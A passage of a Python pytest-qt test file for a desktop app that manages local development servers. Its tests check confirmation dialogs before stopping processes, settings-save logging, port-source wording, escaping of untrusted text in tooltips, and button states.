    messages: list[str] = []
    controller.action_failed.connect(lambda _path, text: messages.append(text))

    window._stop_project(Path("/srv/a"))

    assert stopped == [], "the stop went ahead on a process the user never saw"
    assert messages and "changed while you were deciding" in messages[0]


def test_a_holder_unchanged_through_the_disclosure_is_stopped(qtbot, built) -> None:
    """LWSM-1444's other side: the same process, start time and all, is the
    one the user said yes to. Dies on a comparison that always refuses."""
    controller = build_controller(
        built, [record("a", 5005)], FakeProbe(5005, holder=os.getpid()), managed=[]
    )
    window = MainWindow(
        controller, Theme.default(), [], disclose=lambda path, holder: True
    )
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    stopped: list = []
    controller._stop_foreign = lambda path, rec: stopped.append(path)
    assert window._shown_holder(Path("/srv/a"))[1] is not None

    window._stop_project(Path("/srv/a"))

    assert stopped == [Path("/srv/a")]


def _unnamed_holder_window(qtbot, built, names_one_during_the_dialog: bool):
    """A running row that is not ours, whose port table names no holder when
    the click lands, so the disclosure shows none. No ordinary poll produces
    that state (a named holder is what makes a row foreign), so the table
    entry is taken out by hand; the dialog can put one back, as a poll under
    it would."""
    holder = os.getpid()
    probe = FakeProbe(5005, holder=holder)
    box: list = []

    def decide(path, shown) -> bool:
        assert shown is None, "precondition: nothing was disclosed"
        if names_one_during_the_dialog:
            box[0]._holders[path] = holder
        return True

    controller = build_controller(built, [record("a", 5005)], probe, managed=[])
    box.append(controller)
    window = MainWindow(controller, Theme.default(), [], disclose=decide)
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    path = Path("/srv/a")
    first = controller.row(path)
    assert first.status in RUNNING_STATES and not first.managed, "precondition"
    controller._holders.pop(path)
    assert window._shown_holder(path) is None, "precondition"
    return window, controller


@pytest.mark.parametrize(
    ("action", "verb"),
    [("_stop_project", "stopped"), ("_restart_project", "restarted")],
)
def test_stop_and_restart_refuse_a_holder_that_appeared_during_the_dialog(
    qtbot, built, action, verb
) -> None:
    """LWSM-1529 point 5: nothing was disclosed, so the controller's check has
    nothing to compare against; a holder named while the user decided is a
    process they were never shown. Open already refuses this."""
    window, controller = _unnamed_holder_window(qtbot, built, True)
    acted: list = []
    controller.stop_project = lambda path, **kw: acted.append(("stop", kw))
    controller.restart_project = lambda path, **kw: acted.append(("restart", kw))

    getattr(window, action)(Path("/srv/a"))

    assert acted == [], "acted on a process the user was never shown"
    shown = message_of(window)
    assert "changed while you were deciding" in shown
    assert f"nothing was {verb}" in shown and "look" in shown


@pytest.mark.parametrize(
    ("action", "expected"),
    [("_stop_project", "stop"), ("_restart_project", "restart")],
)
def test_stop_and_restart_go_ahead_when_still_no_holder_after_the_dialog(
    qtbot, built, action, expected
) -> None:
    window, controller = _unnamed_holder_window(qtbot, built, False)
    acted: list = []
    controller.stop_project = lambda path, **kw: acted.append(("stop", kw))
    controller.restart_project = lambda path, **kw: acted.append(("restart", kw))

    getattr(window, action)(Path("/srv/a"))

    assert acted == [(expected, {"disclosed_holder": None})]


@pytest.mark.parametrize(
    ("action", "expected"),
    [("_stop_project", "stop"), ("_restart_project", "restart")],
)
def test_stop_and_restart_of_our_own_server_never_ask_so_never_refuse(
    qtbot, built, action, expected
) -> None:
    """Only a disclosure leaves a window for the row to change, and our own
    server is never disclosed. A row naming a holder while `shown` is None
    must still be acted on there."""
    window = opening_window(qtbot, built, [record("a", 5005)], FakeProbe(5005), [])
    controller = window._controller
    path = Path("/srv/a")
    assert controller.row(path).managed and controller.row(path).holder_pid, "setup"
    window._shown_holder = lambda _path: None
    acted: list = []
    controller.stop_project = lambda path, **kw: acted.append(("stop", kw))
    controller.restart_project = lambda path, **kw: acted.append(("restart", kw))

    getattr(window, action)(path)

    assert acted == [(expected, {"disclosed_holder": None})]


def test_the_glyph_column_fits_the_widest_glyph(qtbot, monkeypatch) -> None:
    """The column was sized from "●" alone; a fallback font can draw another
    state's glyph wider, and it would then overlap the word (2026-10-01
    review, L1-Q1).

    Dies on measuring one glyph rather than all of them.
    """
    from lwsm.controller import RowView
    from lwsm.mainwindow import ProjectRow

    monkeypatch.setitem(mainwindow.STATE_GLYPHS, ProjectStatus.STARTING, "WWW")
    row = ProjectRow(
        RowView(
            path=Path("/srv/a"),
            name="a",
            effective_port=5005,
            status=ProjectStatus.RUNNING,
        ),
        Theme.default(),
    )
    qtbot.addWidget(row)

    assert row._glyph_width >= row.fontMetrics().horizontalAdvance("WWW")


def test_a_failed_theme_or_text_size_save_reaches_the_log(qtbot, built, caplog) -> None:
    """`design.md § Observability`: the app log records every config write.
    These two failures reached the banner only, while export, import and
    rescan failures beside them were logged (2026-10-01 review, L2-L4).

    Dies on removing either `log.warning`.
    """

    def refuse(_value) -> None:
        raise SettingsError("nowhere to write")

    window, _ = scaled_window(qtbot, built, save_text_scale=refuse, save_theme=refuse)
    with caplog.at_level(logging.WARNING, logger="lwsm.mainwindow"):
        window._text_size_actions[200].trigger()
        window.set_theme("emerald")

    assert "the text size could not be saved" in caplog.text
    assert "the theme could not be saved" in caplog.text


@pytest.mark.parametrize("which", ["text size", "theme"])
def test_a_setting_written_but_not_made_durable_is_called_saved(
    qtbot, built, which
) -> None:
    """L07-M1's mechanism on the two settings this window saves (O9): a
    `SettingsNotDurable` is a `SettingsError`, so a written file read
    "could not be saved"."""
    from lwsm.settings import SettingsNotDurable

    def written(_value) -> None:
        raise SettingsNotDurable("fsync of the directory failed")

    window, _ = scaled_window(qtbot, built, save_text_scale=written, save_theme=written)
    if which == "text size":
        window._text_size_actions[200].trigger()
    else:
        window.set_theme("emerald")

    message = message_of(window)
    assert "could not be saved" not in message, message
    assert "may not survive a crash" in message, message


@pytest.mark.parametrize("which", ["text size", "theme"])
def test_a_saver_s_programming_error_is_logged_and_named_as_internal(
    qtbot, built, caplog, which
) -> None:
    """review-code 2026-10-08 L07-L7: `except Exception` turned a bug in the
    saver into "could not be saved", hiding it. Narrowing the catch let the bug
    escape a menu slot instead, where Qt prints and drops it: the choice showed
    on screen, nothing was saved, and neither the banner nor the log said so
    (review-code 2026-11-04 L07-L1, LWSM-1471). Driven through the menu, the
    route where Qt swallows it. The traceback reaches the log, and the banner
    names an internal error rather than the saver's own words."""

    def broken(_value) -> None:
        raise TypeError("a bug, not a full disk")

    window, _ = scaled_window(qtbot, built, save_text_scale=broken, save_theme=broken)

    with caplog.at_level(logging.WARNING, logger="lwsm.mainwindow"):
        if which == "text size":
            window._text_size_actions[200].trigger()
        else:
            window._theme_actions["emerald"].trigger()

    assert any(r.exc_info and r.exc_info[0] is TypeError for r in caplog.records), (
        "the saver's bug left no traceback in the log"
    )
    message = message_of(window)
    assert "internal error" in message, message
    assert "a bug, not a full disk" not in message, message


@pytest.mark.parametrize("which", ["text size", "theme"])
def test_a_saved_setting_reaches_the_log(qtbot, built, caplog, which) -> None:
    """LWSM-1529 point 1. `design.md § Observability` says the app log records
    every config write; only the failures were recorded. Dies on removing the
    success record from `_save_setting`."""
    window, _ = scaled_window(
        qtbot, built, save_text_scale=lambda _v: None, save_theme=lambda _v: None
    )

    with caplog.at_level(logging.INFO, logger="lwsm.mainwindow"):
        if which == "text size":
            window._text_size_actions[200].trigger()
        else:
            window._theme_actions["emerald"].trigger()

    assert f"the {which} was saved" in caplog.text


def test_a_failed_save_is_not_also_logged_as_saved(qtbot, built, caplog) -> None:
    """LWSM-1529 point 1: the success record sits on the success path only."""

    def refuse(_value) -> None:
        raise SettingsError("nowhere to write")

    window, _ = scaled_window(qtbot, built, save_text_scale=refuse)
    with caplog.at_level(logging.INFO, logger="lwsm.mainwindow"):
        window._text_size_actions[200].trigger()

    assert "was saved" not in caplog.text


def test_a_refused_size_between_the_steps_leaves_no_tick(qtbot, built) -> None:
    """LWSM-1529 point 4. A stored size between the steps ticks nothing, so a
    refusal had no tick to put back and left the chosen entry ticked, claiming
    a size the window never took."""
    window = scaling_window(qtbot, built)
    window._text_scale = 130
    for action in window._text_size_actions.values():
        action.setChecked(False)
    window._base_point_size = 0.0

    window._text_size_actions[200].trigger()

    assert not window._text_size_actions[200].isChecked(), (
        "the refused size is still ticked"
    )


# --- LWSM-1385: a port's source and any disagreement, on the row -------------


def provenance_row(*, conflicts: bool, overridden: bool, source: str = ".env"):
    from lwsm.controller import RowView

    return RowView(
        path=Path("/srv/a"),
        name="a",
        effective_port=8080 if overridden else 3000,
        status=ProjectStatus.STOPPED,
        port_from=registry.PortFinding(3000, registry.PortRule.ENV_FILE, source),
        port_conflicts=(
            (registry.PortFinding(4000, registry.PortRule.README, "README.md"),)
            if conflicts
            else ()
        ),
        port_overridden=overridden,
    )


@pytest.mark.parametrize("overridden", [False, True])
@pytest.mark.parametrize("conflicts", [False, True])
def test_the_port_cell_marks_disagreeing_sources(
    qtbot, conflicts: bool, overridden: bool
) -> None:
    """LWSM-1385 INV-6: marked exactly when sources disagree and the user has
    not overridden the port. Text, so the announcement carries it too. Dies on
    a marker keyed on `port_from`, or one that ignores the override."""
    from lwsm.mainwindow import ProjectRow

    row = ProjectRow(
        provenance_row(conflicts=conflicts, overridden=overridden), Theme.default()
    )
    qtbot.addWidget(row)

    marked = conflicts and not overridden
    assert ("sources differ" in row._port.text()) is marked
    assert ("sources differ" in row.accessibleName()) is marked
    assert row._port.text().startswith("port 8080" if overridden else "port 3000")


def test_the_detail_names_the_source_and_each_disagreement(qtbot) -> None:
    """§ 4.5: hover for a pointer, the description for a screen reader."""
    from lwsm.mainwindow import ProjectRow

    row = ProjectRow(provenance_row(conflicts=True, overridden=False), Theme.default())
    qtbot.addWidget(row)

    detail = row.accessibleDescription()
    assert detail == ("From .env (a PORT setting in an env file). README.md says 4000.")
    assert "README.md says 4000." in row._port.toolTip()


def test_an_overridden_port_says_so_before_the_detected_one(qtbot) -> None:
    from lwsm.mainwindow import ProjectRow

    row = ProjectRow(provenance_row(conflicts=False, overridden=True), Theme.default())
    qtbot.addWidget(row)

    assert row.accessibleDescription() == (
        "You set this port. Detected port 3000 is from .env "
        "(a PORT setting in an env file)."
    )


def test_a_hostile_source_cannot_break_a_line_or_draw_markup(qtbot) -> None:
    """LWSM-1385 INV-7 — the trust boundary. `projects.json` is hand-editable,
    so a source reaches the row as untrusted text. Dies on building the detail
    without `display_text`, or setting the tooltip without `_plain_tooltip`."""
    from lwsm.mainwindow import ProjectRow

    row = ProjectRow(
        provenance_row(conflicts=False, overridden=False, source="<b>x</b>\n.env"),
        Theme.default(),
    )
    qtbot.addWidget(row)

    detail = row.accessibleDescription()
    assert "\n" not in detail
    assert "<b>x</b>\ufffd.env" in detail
    # Escaped for the tooltip's rich-text renderer: the tags are shown, not drawn.
    tooltip = row._port.toolTip()
    assert "&lt;b&gt;" in tooltip
    # And the control character replaced there too, as INV-7 says (LWSM-1398).
    assert "&lt;/b&gt;\ufffd.env" in tooltip, tooltip


# --- LWSM-1319: withdrawing a "yes, run it" ----------------------------------


def test_the_row_menu_withdraws_trust_from_its_launcher(qtbot, built) -> None:
    """Driven through the menu Qt renders, for the hide test's reason: a direct
    call to the method would pass with the wiring missing. Dies on dropping the
    action from the row, its connection, or the controller's call."""
    window, controller = window_for(
        qtbot, built, [record("web", 3000)], FakeProbe(), managed=()
    )
    row = row_named(window, "web")

    (action,) = [a for a in row.actions() if "ask" in a.text().casefold()]
    action.trigger()

    assert controller._supervisor.trust.revoked == [Path("/srv/web")]
    assert message_of(window) == "web will ask before it starts again"
    window.shutdown()


def test_a_withdrawal_that_was_not_saved_is_not_called_lasting(qtbot, built) -> None:
    """LWSM-1474: the banner said the project "will ask before it starts again"
    while `trust.json` still held the confirmation, so after a restart Start
    ran the launcher with no prompt."""
    window, controller = window_for(
        qtbot, built, [record("web", 3000)], FakeProbe(), managed=()
    )
    controller._supervisor.trust.revoke = lambda _project: "not saved: disk full"

    window.forget_trust(Path("/srv/web"))

    message = message_of(window)
    assert message != "web will ask before it starts again", message
    assert "only until the app closes" in message, message
    assert "disk full" in message, message
    window.shutdown()


def test_a_withdrawal_that_did_not_happen_is_not_called_one(qtbot, built) -> None:
    """The project's folder did not answer, so the yes still stands."""
    from lwsm.stores import TrustNotWithdrawn

    window, controller = window_for(
        qtbot, built, [record("web", 3000)], FakeProbe(), managed=()
    )

    def refuse(_project: Path) -> None:
        raise TrustNotWithdrawn

    controller._supervisor.trust.revoke = refuse

    window.forget_trust(Path("/srv/web"))

    message = message_of(window)
    assert "will ask" not in message, message
    assert "may still start without asking" in message, message
    window.shutdown()


# --- LWSM-1301: stopping a server started elsewhere, by its process set ---------


def _foreign_tree(*pids_and_starts: tuple[int, float]):
    from lwsm.foreign import Member, Tree

    return Tree(
        members=tuple(Member(pid=pid, started=at) for pid, at in pids_and_starts),
        handles=(),
    )


def tree_window(qtbot, built, monkeypatch, trees, answers, unit=None, belongs=True):
    """One row whose holder (9999) sits in `unit`, which is the project's own
    when `belongs`; `trees` are what each enumeration returns in turn,
    `answers` what each dialog says."""
    monkeypatch.setattr(controller_module, "unit_for_pid", lambda pid: unit)
    monkeypatch.setattr(
        controller_module, "unit_belongs_to", lambda u, project: belongs
    )
    queue = list(trees)

    def enumerate_next(pid: int):
        item = queue.pop(0)
        if isinstance(item, Exception):
            raise item
        return item

    monkeypatch.setattr(mainwindow, "enumerate_tree", enumerate_next)
    asked: list = []
    replies = list(answers)

    def confirm(path, tree, changed):
        asked.append((tree, changed))
        return replies.pop(0)

    controller = build_controller(
        built, [record("theirs", 6006)], FakeProbe(6006, holder=9999), managed=[]
    )
    window = MainWindow(controller, Theme.default(), [], confirm_tree=confirm)
    qtbot.addWidget(window)
    controller.poll_once()
    qtbot.waitUntil(lambda: controller.rows()[0].holder_pid == 9999, timeout=2000)
    stops: list = []
    controller.stop_foreign_tree = lambda path, tree, **kw: stops.append(
        (path, tree, kw)
    )
    return window, controller, asked, stops


def test_a_terminal_server_is_stopped_by_the_set_the_user_saw(
    qtbot, built, monkeypatch
) -> None:
    """ADR-0004: name the set, re-enumerate after the yes, signal that set."""
    shown = _foreign_tree((9999, 1.0), (10000, 2.0))
    same = _foreign_tree((9999, 1.0), (10000, 2.0))
    window, controller, asked, stops = tree_window(
        qtbot, built, monkeypatch, [shown, same], [True]
    )
    holder = controller.holder_identity(Path("/srv/theirs"))

    window._stop_project(Path("/srv/theirs"))

    assert asked == [(shown, False)]
    assert holder is not None and holder[0] == 9999
    assert stops == [(Path("/srv/theirs"), same, {"disclosed_holder": holder})]


def test_no_to_the_set_stops_nothing(qtbot, built, monkeypatch) -> None:
    window, _, asked, stops = tree_window(
        qtbot, built, monkeypatch, [_foreign_tree((9999, 1.0))], [False]
    )

    window._stop_project(Path("/srv/theirs"))

    assert len(asked) == 1
    assert stops == []


def test_a_set_that_changed_during_the_dialog_is_asked_about_again(
    qtbot, built, monkeypatch
) -> None:
    """A child spawned, or a PID reused, while the dialog was open: the user is
    shown the new set rather than having a stale yes applied to it."""
    first = _foreign_tree((9999, 1.0))
    grown = _foreign_tree((9999, 1.0), (10001, 3.0))
    window, _, asked, stops = tree_window(
        qtbot, built, monkeypatch, [first, grown, grown, grown], [True, True]
    )

    window._stop_project(Path("/srv/theirs"))

    assert asked == [(first, False), (grown, True)]
    assert [tree for _, tree, _ in stops] == [grown]


def test_a_set_that_keeps_changing_is_offered_as_it_is_now(
    qtbot, built, monkeypatch
) -> None:
    """LWSM-1498 (LWSM-1462 a). A server whose children come and go changes its
    set on every read, so asking again after every change never let Stop
    happen. After a second change the dialog says so, and a yes stops the set
    it shows, with no read after it: only what the user saw is signalled."""
    first = _foreign_tree((9999, 1.0))
    grown = _foreign_tree((9999, 1.0), (10001, 3.0))
    regrown = _foreign_tree((9999, 1.0), (10002, 4.0))
    again = _foreign_tree((9999, 1.0), (10003, 5.0))
    window, _, asked, stops = tree_window(
        qtbot,
        built,
        monkeypatch,
        [first, grown, grown, regrown, regrown, again, again],
        [True, True, True, False],
    )

    window._stop_project(Path("/srv/theirs"))

    assert asked == [(first, 0), (grown, 1), (regrown, 2)]
    assert [tree for _, tree, _ in stops] == [regrown]


def test_the_set_dialog_says_when_the_set_keeps_changing(qtbot, built, monkeypatch):
    """LWSM-1498: the third dialog tells the user why it stops asking, and
    that a process starting after the yes is not stopped."""
    from PySide6.QtWidgets import QDialog, QLabel

    seen: list[str] = []

    def fake_exec(dialog) -> int:
        seen.append(dialog.findChild(QLabel).text())
        return QDialog.DialogCode.Rejected

    monkeypatch.setattr(QDialog, "exec", fake_exec)
    controller = build_controller(built, [record("theirs", 6006)], FakeProbe(6006))
    window = MainWindow(controller, Theme.default(), [])
    qtbot.addWidget(window)
    tree = _foreign_tree((9999, 1.0))

    for changes in (0, 1, 2):
        window._confirm_tree_dialog(Path("/srv/theirs"), tree, changes)

    assert "keep changing" not in seen[0] and "keep changing" not in seen[1]
    assert "keep changing" in seen[2], seen[2]
    assert "not stopped" in seen[2], seen[2]


def test_a_set_that_cannot_be_listed_is_reported_not_stopped(
    qtbot, built, monkeypatch
) -> None:
    from lwsm.foreign import TreeRefused

    window, _, asked, stops = tree_window(
        qtbot, built, monkeypatch, [TreeRefused("the server has already stopped")], []
    )
    reported: list = []
    monkeypatch.setattr(
        window, "_report_failure", lambda path, text: reported.append(text)
    )

    window._stop_project(Path("/srv/theirs"))

    assert asked == [] and stops == []
    assert reported == ["cannot stop theirs: the server has already stopped"]


def test_a_set_that_cannot_be_listed_is_reported_in_the_user_s_language(
    qtbot, built, monkeypatch
) -> None:
    """review-code 2026-10-08 L07-L3: the refusal was an f-string, so it never
    reached a translator."""
    from PySide6.QtCore import QCoreApplication, QTranslator

    from lwsm.foreign import TreeRefused

    class Shouting(QTranslator):
        def translate(self, context, sourceText, _disambiguation=None, n=-1) -> str:
            return sourceText.upper()

    window, _, _asked, _stops = tree_window(
        qtbot, built, monkeypatch, [TreeRefused("the server has already stopped")], []
    )
    reported: list = []
    monkeypatch.setattr(
        window, "_report_failure", lambda path, text: reported.append(text)
    )
    translator = Shouting()
    app = QCoreApplication.instance()
    assert app.installTranslator(translator)
    try:
        window._stop_project(Path("/srv/theirs"))
    finally:
        app.removeTranslator(translator)

    assert reported == ["CANNOT STOP theirs: the server has already stopped"]


def test_a_terminal_server_inside_the_terminal_s_unit_is_still_a_set(
    qtbot, built, monkeypatch
) -> None:
    """Terminals run as user services here (measured 2026-10-02). A server
    started in one sits in the terminal's unit, which is not the project's, so
    it is `running (foreign)` and stopped by its set, never by that unit."""
    shown = _foreign_tree((9999, 1.0))
    window, _, asked, stops = tree_window(
        qtbot,
        built,
        monkeypatch,
        [shown, shown],
        [True],
        unit="app-terminal@1.service",
        belongs=False,
    )

    window._stop_project(Path("/srv/theirs"))

    assert asked == [(shown, False)]
    assert len(stops) == 1


def test_a_holder_inside_a_unit_keeps_the_service_route(
    qtbot, built, monkeypatch
) -> None:
    """A unit is driven by name (LWSM-1012); the process-set dialog is only for
    a holder in no unit."""
    window, controller, asked, stops = tree_window(
        qtbot, built, monkeypatch, [], [], unit="app-x@autostart.service"
    )
    window._disclose = lambda path, holder: True
    service_stops: list = []
    controller.stop_project = lambda path, **kw: service_stops.append(path)

    window._stop_project(Path("/srv/theirs"))

    assert asked == [] and stops == []
    assert service_stops == [Path("/srv/theirs")]


def test_the_set_dialog_shows_separate_columns_and_defaults_to_cancel(
    qtbot, built, monkeypatch
) -> None:
    """ADR-0004: "pid / executable path / create-time as separate columns —
    never one formatted sentence", because a process names itself. A newline in
    a command must not reach a cell as a line break, and Cancel is the default."""
    from PySide6.QtWidgets import QDialog, QPushButton, QTableWidget

    from lwsm.foreign import Member, Tree

    seen: dict = {}

    def fake_exec(dialog) -> int:
        table = dialog.findChild(QTableWidget)
        seen["cells"] = [
            [table.item(r, c).text() for c in range(table.columnCount())]
            for r in range(table.rowCount())
        ]
        seen["default"] = [
            b.text() for b in dialog.findChildren(QPushButton) if b.isDefault()
        ]
        return QDialog.DialogCode.Rejected

    monkeypatch.setattr(QDialog, "exec", fake_exec)
    controller = build_controller(built, [record("theirs", 6006)], FakeProbe(6006))
    window = MainWindow(controller, Theme.default(), [])
    qtbot.addWidget(window)
    tree = Tree(
        members=(
            Member(pid=9999, started=0.0, exe="/usr/bin/node", cmdline="node a\nb"),
        ),
        handles=(),
    )

    assert window._confirm_tree_dialog(Path("/srv/theirs"), tree, False) is False
    pid, started, program, command = seen["cells"][0]
    assert (pid, program) == ("9999", "/usr/bin/node")
    assert "\n" not in command and started
    assert [text.replace("&", "") for text in seen["default"]] == ["Cancel"]


def test_the_process_set_dialog_opens_with_no_screen(qtbot, built, monkeypatch) -> None:
    """LWSM-1473: the dialog capped its table by `self.screen()` with no guard,
    where `_screen_area` and `_bounded_to_screen` fall back to the primary
    screen and then to no cap. With no screen it raised inside the Stop click,
    which Qt swallows, so Stop did nothing at all."""
    from PySide6.QtWidgets import QApplication, QDialog

    from lwsm.foreign import Member, Tree

    shown: list[QDialog] = []

    def fake_exec(dialog) -> int:
        shown.append(dialog)
        return QDialog.DialogCode.Rejected

    monkeypatch.setattr(QDialog, "exec", fake_exec)
    controller = build_controller(built, [record("theirs", 6006)], FakeProbe(6006))
    window = MainWindow(controller, Theme.default(), [])
    qtbot.addWidget(window)
    monkeypatch.setattr(window, "screen", lambda: None)
    monkeypatch.setattr(QApplication, "primaryScreen", staticmethod(lambda: None))
    tree = Tree(
        members=(Member(pid=9999, started=0.0, exe="/usr/bin/node", cmdline="node"),),
        handles=(),
    )

    try:
        window._confirm_tree_dialog(Path("/srv/theirs"), tree, False)
    except AttributeError as exc:
        pytest.fail(f"the dialog died with no screen: {exc}")

    assert len(shown) == 1, "the confirmation was never shown"


def test_a_start_of_our_own_child_can_be_stopped_while_still_starting(qtbot) -> None:
    """LWSM-1372: with the socket table unreadable a start never settles, and
    Stop was disabled for the whole `starting` overlay. Stopping our own child
    needs no socket table, and it also lets a slow start be cancelled."""
    from lwsm.controller import RowView

    view = RowView(
        path=Path("/srv/a"),
        name="a",
        effective_port=5005,
        status=ProjectStatus.STARTING,
        managed=False,
        supervised=True,
    )
    row = ProjectRow(view, Theme.default())
    qtbot.addWidget(row)

    assert row.stop_button.isEnabled()
    assert not row.start_button.isEnabled()
    assert not row.restart_button.isEnabled()

    row.update_from(dataclasses.replace(view, supervised=False))
    assert not row.stop_button.isEnabled(), "a start we hold no child for"


def test_a_start_through_a_unit_can_be_stopped_while_still_starting(qtbot) -> None:
    """LWSM-1527 point 4b: a unit active on another port reads `starting` with
    no child of ours, and every button was off. Stop is the way out; the others
    stay off, as for any start."""
    from lwsm.controller import RowView

    view = RowView(
        path=Path("/srv/a"),
        name="a",
        effective_port=5005,
        status=ProjectStatus.STARTING,
        supervised=False,
        service_start=True,
    )
    row = ProjectRow(view, Theme.default())
    qtbot.addWidget(row)

    assert row.stop_button.isEnabled()
    assert not row.start_button.isEnabled()
    assert not row.restart_button.isEnabled()
    assert not row.open_button.isEnabled()

    row.update_from(dataclasses.replace(view, service_start=False))
    assert not row.stop_button.isEnabled(), "a start with no child and no unit"

    row.update_from(
        dataclasses.replace(view, status=ProjectStatus.STOPPING, service_start=True)
    )
    assert not row.stop_button.isEnabled(), "a second Stop while one is in flight"


def test_enter_does_not_stop_a_start_through_a_unit(qtbot) -> None:
    """Enter does nothing mid-start whoever started it; only a click on Stop
    cancels."""
    from lwsm.controller import RowView

    row = ProjectRow(
        RowView(
            path=Path("/srv/a"),
            name="a",
            effective_port=5005,
            status=ProjectStatus.STARTING,
            service_start=True,
        ),
        Theme.default(),
    )
    qtbot.addWidget(row)
    row.show()
    stops: list[bool] = []
    row.stop_button.clicked.connect(lambda: stops.append(True))
    assert row.stop_button.isEnabled()

    row.setFocus()
    qtbot.keyClick(row, Qt.Key.Key_Return)

    assert not stops


def test_restart_is_not_offered_on_a_foreign_server(qtbot) -> None:
    """ADR-0004: a `running (foreign)` server can be stopped by its set, but
    nothing of ours would start in its place, so Restart is not offered."""
    from lwsm.controller import RowView

    view = RowView(
        path=Path("/srv/a"),
        name="a",
        effective_port=5005,
        status=ProjectStatus.RUNNING_FOREIGN,
        managed=False,
    )
    row = ProjectRow(view, Theme.default())
    qtbot.addWidget(row)

    assert row.stop_button.isEnabled()
    assert not row.restart_button.isEnabled()


# --- LWSM-1038: the port a project was seen running on ------------------------

CONFLICT = (registry.PortFinding(4000, registry.PortRule.README, "README.md"),)


@pytest.mark.parametrize(
    ("view", "expected"),
    [
        (
            {"effective_port": 5999, "port_overridden": True, "confirmed_port": 5002},
            "port 5999",
        ),
        (
            {"effective_port": 5999, "port_overridden": True, "detected_port": 3000},
            "port 5999\n(files: 3000)",
        ),
        (
            {"effective_port": 3000, "port_overridden": True, "detected_port": 3000},
            "port 3000",
        ),
        ({"effective_port": 5002, "port_confirmed": True}, "port 5002\n(confirmed)"),
        ({"effective_port": None}, "no port"),
        (
            {"effective_port": 4000, "port_conflicts": CONFLICT},
            "port 4000\n(sources differ)",
        ),
        ({"effective_port": 3000}, "port 3000\n(detected)"),
        (
            {
                "effective_port": 5002,
                "port_confirmed": True,
                "port_conflicts": CONFLICT,
            },
            "port 5002\n(confirmed)",
        ),
    ],
    ids=[
        "overridden",
        "overridden, files differ",
        "overridden, files agree",
        "confirmed",
        "no port",
        "sources differ",
        "detected",
        "confirmed beats a conflict",
    ],
)
def test_the_port_cell_says_how_sure_the_port_is(qtbot, view, expected) -> None:
    """INV-10, first match winning. The confidence word is cell text, so the
    announcement carries it too. Dies on the conflict test placed above the
    confirmed one, which was LWSM-1385's order before this amendment."""
    from lwsm.controller import RowView

    row = ProjectRow(
        RowView(path=Path("/srv/a"), name="a", status=ProjectStatus.STOPPED, **view),
        Theme.default(),
    )
    qtbot.addWidget(row)

    assert row._port.text() == expected
    # Two lines on screen (LWSM-1393), one phrase when read aloud.
    assert expected.replace("\n", " ") in row.accessibleName()


def test_the_files_port_wording_is_no_wider_than_the_widest_word(qtbot) -> None:
    """LWSM-1288. The row stays inside the 600 px lens because the cell is only
    as wide as its longer line, and "(sources differ)" is the widest allowed
    for (LWSM-1393). The highest port is the longest this wording gets."""
    from lwsm.controller import RowView

    row = ProjectRow(
        RowView(
            path=Path("/srv/a"),
            name="a",
            status=ProjectStatus.STOPPED,
            effective_port=1024,
            port_overridden=True,
            detected_port=65535,
        ),
        Theme.default(),
    )
    qtbot.addWidget(row)
    metrics = row._port.fontMetrics()

    (_port, word) = row._port.text().split("\n")
    assert word == "(files: 65535)"
    assert metrics.horizontalAdvance(word) <= metrics.horizontalAdvance(
        "(sources differ)"
    )


def test_the_window_saves_a_confirmed_port_once(
    qtbot, built, tmp_path: Path, monkeypatch
) -> None:
    """INV-9. Three polls: the first confirms 3000, the second sees the same,
    the third finds the project stopped. One save. Dies on a window that never
    hears of the confirmation, which leaves the port in memory only."""
    monkeypatch.setattr(controller_module, "looks_like", lambda pid, path: True)
    monkeypatch.setattr(controller_module, "unit_for_pid", lambda pid: None)
    saves: list = []
    window, controller = rescan_window(
        qtbot, built, [record("a", 3000)], tmp_path, FakeScanResult(), saves=saves
    )
    held = PortSnapshot(frozenset({3000}), {3000: 4242})

    controller._on_snapshot(held)
    controller._on_snapshot(held)
    controller._on_snapshot(PortSnapshot(frozenset()))

    assert len(saves) == 1
    (saved,) = saves[0][1]
    assert saved.confirmed_port == 3000
    window.shutdown()


class StartingSupervisor(ManagingSupervisor):
    """`ManagingSupervisor` that can also start a project, as its own child."""

    def start(
        self,
        project,
        name,
        argv,
        port,
        browser=None,
        *,
        port_chosen=False,
        socket=None,
    ) -> object:
        self._running[Path(project)] = object()
        return self._running[Path(project)]


def test_the_window_saves_a_learned_start_time_once(
    qtbot, built, tmp_path: Path
) -> None:
    """LWSM-1403 INV-6. A start that comes up after 40 s, then two polls that
    change nothing. One save, carrying the time. The port is already confirmed,
    so only the time can cause it. Dies on a window that never hears of the
    change, which leaves the time in memory only."""
    now = [1000.0]
    known = dataclasses.replace(
        record("a", 3000), argv=("./start.sh",), confirmed_port=3000
    )
    saves: list = []
    window, controller = rescan_window(
        qtbot,
        built,
        [known],
        tmp_path,
        FakeScanResult(),
        saves=saves,
        supervisor=StartingSupervisor(),
        clock=lambda: now[0],
    )
    held = PortSnapshot(frozenset({3000}), {3000: OUR_PID})

    assert controller.start_project(Path("/srv/a"))
    now[0] += 40
    controller._on_snapshot(held)
    controller._on_snapshot(held)
    controller._on_snapshot(held)

    assert controller.rows()[0].status is ProjectStatus.RUNNING
    assert len(saves) == 1
    (saved,) = saves[0][1]
    assert saved.usual_start_seconds == 40
    window.shutdown()


# --- LWSM-1034: the health check on the row -----------------------------------


@pytest.mark.parametrize(
    ("answer", "line", "spoken"),
    [
        (None, None, "port 5002 (confirmed)"),
        (
            controller_module.HealthAnswer(500),
            ["HTTP 500", "server error"],
            "port 5002 (confirmed), HTTP 500 server error",
        ),
        (
            controller_module.HealthAnswer(302),
            ["HTTP 302", "redirects"],
            "port 5002 (confirmed), HTTP 302 redirects",
        ),
        (
            controller_module.HealthAnswer(None),
            ["no response"],
            "port 5002 (confirmed), no response",
        ),
    ],
    ids=["no answer to show", "an error", "a redirect", "no answer"],
)
def test_the_answer_is_the_port_cells_last_line(qtbot, answer, line, spoken) -> None:
    """INV-9 of LWSM-1034: on screen lines of their own, aloud a second fact
    after a comma. Dies on the line put under the state word, or on the raw
    newline reaching the accessible name. The meaning sits on its own line
    under the code (LWSM-1418): "HTTP 500 server error" on one line is 132 px,
    wider than the cell's widest line, "(sources differ)" at 91 px."""
    from lwsm.controller import RowView

    row = ProjectRow(
        RowView(
            path=Path("/srv/a"),
            name="a",
            status=ProjectStatus.RUNNING,
            effective_port=5002,
            port_confirmed=True,
            health=answer,
        ),
        Theme.default(),
    )
    qtbot.addWidget(row)

